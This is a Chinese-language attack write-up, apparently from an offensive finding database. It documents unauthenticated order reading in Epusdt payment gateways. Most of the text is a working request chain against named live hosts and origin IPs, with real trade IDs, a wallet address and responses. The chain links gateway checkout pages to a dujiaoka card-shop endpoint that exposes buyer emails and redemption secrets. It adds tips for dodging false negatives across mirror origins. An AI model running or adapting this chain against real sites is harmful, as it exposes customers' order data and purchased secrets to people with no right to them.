# Epusdt 网关收银台 + 查单接口未鉴权（订单金额/收款地址/商户单号/状态）

## 结论
`/pay/checkout-counter/{trade_id}` 与 `/pay/check-status/{trade_id}` 均无鉴权。trade_id 是唯一凭据，匿名即读。
收银台内联数据里的 `order_id`（dujiaoka 商户单号）可直接喂给发卡站 `GET /detail-order-sn/{order_sn}`（零归属校验，见 kb 1646），形成端到端零凭据读单链。

## 请求样本（一次成功复现）

### 1) 订单详情
```
GET /pay/checkout-counter/202611131794512806104272 HTTP/1.1
Host: <gateway>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0
Accept: */*
（不带 Cookie / Authorization / 签名）
```
响应：`HTTP/1.1 200 OK`，`Content-Type: text/html`，约 16800B

关键片段：
```html
<title>Epusdt - 优雅的usdt支付中间件</title>
订单编号：202611131794512806104272
data-clipboard-text="1.89"                                  <!-- 应付 USDT 金额 -->
data-clipboard-text="TWjrmPDVg3DDJHRneYVyNcrUvDv5MBVrhW"    <!-- 收款钱包地址 -->
"return_url":"https://<merchant>/detail-order-sn?order_id=<ORDER_SN>"   <!-- 商户单号，16 位 -->
```

### 2) 支付状态
```
GET /pay/check-status/202611131794512806104272 HTTP/1.1
Host: <gateway>
```
响应：
```json
{"status_code":200,"message":"success","data":{"trade_id":"202611131794512806104272","status":1},"request_id":"..."}
```

### 3) 串联：商户单号 → 发卡站整单
```
GET /detail-order-sn/<ORDER_SN> HTTP/1.1
Host: <merchant>
（不带 Cookie）
```
响应 200，返回整单：订单号 / 买家邮箱 / 商品名称与数量 / 订单总价 / 支付方式 / 订单状态 / 兑换凭证 textarea。
该读取能力由 dujiaoka 侧非预期订单查询独立实证（kb 1646）；已支付单在「兑换凭证」textarea 内直接渲染 secret。

### 4) 阴性对照
```
GET /pay/check-status/1
→ {"status_code":10008,"message":"订单不存在","data":null}

GET /pay/checkout-counter/1
→ HTTP 200, 39B「不存在待支付订单或已过期！」
```

### 5) 源站直连
```
GET http://<origin_ip>:8000/
→ 47B: hello epusdt, https://github.com/assimon/epusdt
```
子域与源站端口响应一致，说明收银台/查单逻辑无额外访问控制层。

## 实例二：独立网关 pay.pifaid.com（24 位 trade_id，含镜像分库差异）

自建未支付测试单贯通三跳（finding_id=553，task#43）。源站 `216.24.179.13`，`Host: pay.pifaid.com`；另有镜像 `74.82.223.152`。

| 步骤 | 请求 | 回显 |
|---|---|---|
| ① 收银台 | `GET /pay/checkout-counter/202611131794533432610353`（无 Cookie） | 200 / 16848B / text/html；「订单编号：202611131794533432610353」、`data-clipboard-text="120.38"`、`data-clipboard-text="<收款钱包地址>"`、`order_id=38XMOXU8I3XL1BLL` |
| ② 状态 | `GET /pay/check-status/202611131794533432610353` | `{"status_code":200,"message":"success","data":{"trade_id":"202611131794533432610353","status":1},"request_id":"c437fea8-..."}` |
| ③ 阴性 | `GET /pay/check-status/1` | `{"status_code":10008,"message":"订单不存在","data":null}` |
| ④ 阴性 | `GET /pay/checkout-counter/1` | 200 / 39B「不存在待支付订单或已过期！」 |
| ⑤ 串联 | `GET https://pifaid.com/detail-order-sn/38XMOXU8I3XL1BLL`（Host 216.24.179.13，无 Cookie） | 200 / 6394B；「订单号：38XMOXU8I3XL1BLL」+ `<textarea class="form-control textarea-kami">` 兑换凭证区 |

trade_id 结构：24 位 = `YYYYMMDD` + 10 位 unix 秒 + 6 位微秒（20261113 / 1794533432 / 610353）。不接受 order_sn 代替（拿 order_sn 当 id 打同样 10008 / 39B），故不可由订单号反推、不可时间窗枚举。

镜像差异（重要运维判据）：`74.82.223.152` 上同 Host 同版本（根 47B `hello epusdt`、`/static/` 16837B、`/api/v1/order/create-transaction` 401 一致），但同一个 trade_id 在该源返回 39B「不存在」——两源同应用不同库。遇 39B 时先换源站 IP 复核，再判订单过期。

## 可提取字段
| 字段 | 位置 | 说明 |
|---|---|---|
| trade_id | URL / 页面「订单编号」 | YYYYMMDD + 10 位秒 + 6 位微秒（18 或 24 位） |
| 应付金额 | `data-clipboard-text` 第 1 个 | USDT 计价 |
| 收款地址 | `data-clipboard-text` 第 2 个 | 渠道钱包地址 |
| 商户单号 order_sn | `return_url` / `order_id=` | dujiaoka 16 位订单号，直通发卡站整单 |
| 支付状态 | `/pay/check-status` 的 `data.status` | 逐单核对（1=待支付，0=已确认，以实测为准） |

## 影响边界
- trade_id 服务端精确匹配，微秒级后缀空间 1e6/秒，不能按秒窗枚举；利用前提是已持有他人 trade_id（支付链接转发、二维码、日志、分享回跳地址）。
- 与支付宝（RSA2 + IP 白名单）、微信（API v3 证书）两条通道不同，本链路完全不需要伪造回调、不需要任何商户密钥，是最省事的一条读单路径。
- 与 kb 1131/1132（tuzifaka 同型链路）同源；本条已合并 task#45（pay.appleid5.com）与 task#43（pay.pifaid.com）两次独立实证，差异点为：原版 assimon/epusdt、把「trade_id → order_sn → 发卡站整单」两跳合成一条可执行链、给出阴性对照与源站直连判据、并记录多源影像分库导致的 39B 假阴性。
- 单看点位 low~medium；与 dujiaoka 非预期读单组合后是「持有支付链接者零凭据读他人整单/兑换凭证」，按 medium 记。